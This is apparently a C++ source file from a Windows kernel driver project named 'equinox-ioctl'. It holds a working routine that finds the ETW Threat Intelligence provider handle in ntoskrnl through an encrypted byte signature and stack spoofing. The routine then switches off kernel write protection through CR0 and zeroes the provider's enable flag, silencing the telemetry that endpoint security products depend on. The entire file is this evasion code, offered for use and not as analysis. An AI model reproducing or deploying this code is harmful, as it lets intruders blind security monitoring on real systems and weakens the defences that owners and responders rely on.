#include "etw.h"
#include "../../impl/kernel_exports.h"
#include "../../impl/pattern_scan.h"
#include "../../impl/stack_spoof.h"
#include "../../impl/string_encryption.h"
#include "../memory/phys/structures.h"

namespace stealth {
    namespace etw {
        //credits to wavestone-cdt, took inspiration from EDRSandblast repository
        NTSTATUS disable_etw_ti_provider() {
            SPOOF_FUNC;

            uintptr_t ntos_base = kernel::get_ntos_base_address();
            if (!ntos_base)
                return STATUS_NOT_FOUND;

            //EtwThreatIntProvRegHandle
            auto sig = encrypt_string_key(
                "\x48\x8B\x0D\x00\x00\x00\x00\x48\x85\xC9\x74\x00\x48\x8D\x05",
                '5', '3'
            );
            auto mask = encrypt_string_key("xxx????xxxx?xxx", '5', '3');

            uintptr_t provider_ref = pattern::find_pattern(ntos_base, sig.decrypt(), mask.decrypt());

            sig.clear();
            mask.clear();

            if (!provider_ref)
                return STATUS_NOT_FOUND;

            LONG offset = *reinterpret_cast<PLONG>(provider_ref + 3);
            uintptr_t etw_threat_int_prov_reg_handle = provider_ref + 7 + offset;

            uintptr_t provider_handle = *reinterpret_cast<uintptr_t*>(etw_threat_int_prov_reg_handle);
            if (!provider_handle)
                return STATUS_UNSUCCESSFUL;

            uintptr_t guid_entry = *reinterpret_cast<uintptr_t*>(provider_handle + 0x20); //_ETW_GUID_ENTRY* GuidEntry
            if (!guid_entry)
                return STATUS_UNSUCCESSFUL;

            uintptr_t provider_enable_info_addr = guid_entry + 0x60; //_TRACE_ENABLE_INFO ProviderEnableInfo = 0x60

            CR0 cr0{};
            cr0.value = __readcr0();
            cr0.write_protect = 0;
            __writecr0(cr0.value);

            *reinterpret_cast<ULONG*>(provider_enable_info_addr) = 0;

            cr0.write_protect = 1;
            __writecr0(cr0.value);

            return STATUS_SUCCESS;
        }
      
        NTSTATUS disable_etw_ti_logging() {
            SPOOF_FUNC;

            NTSTATUS status = STATUS_SUCCESS;

            
            status = disable_etw_ti_provider();
            if (!NT_SUCCESS(status)) {
                DbgPrintEx(
                    DPFLTR_IHVDRIVER_ID,
                    DPFLTR_INFO_LEVEL,
                    "[equinox-ioctl] disable_etw_ti_provider failed (status=0x%X)\n",
                    status
                );

            }
            else

            DbgPrintEx(
                DPFLTR_IHVDRIVER_ID,
                DPFLTR_INFO_LEVEL,
                "[equinox-ioctl] disable_etw_ti_provider successful (status=0x%X)\n",
                status
            );

            return status;
        }
    }
}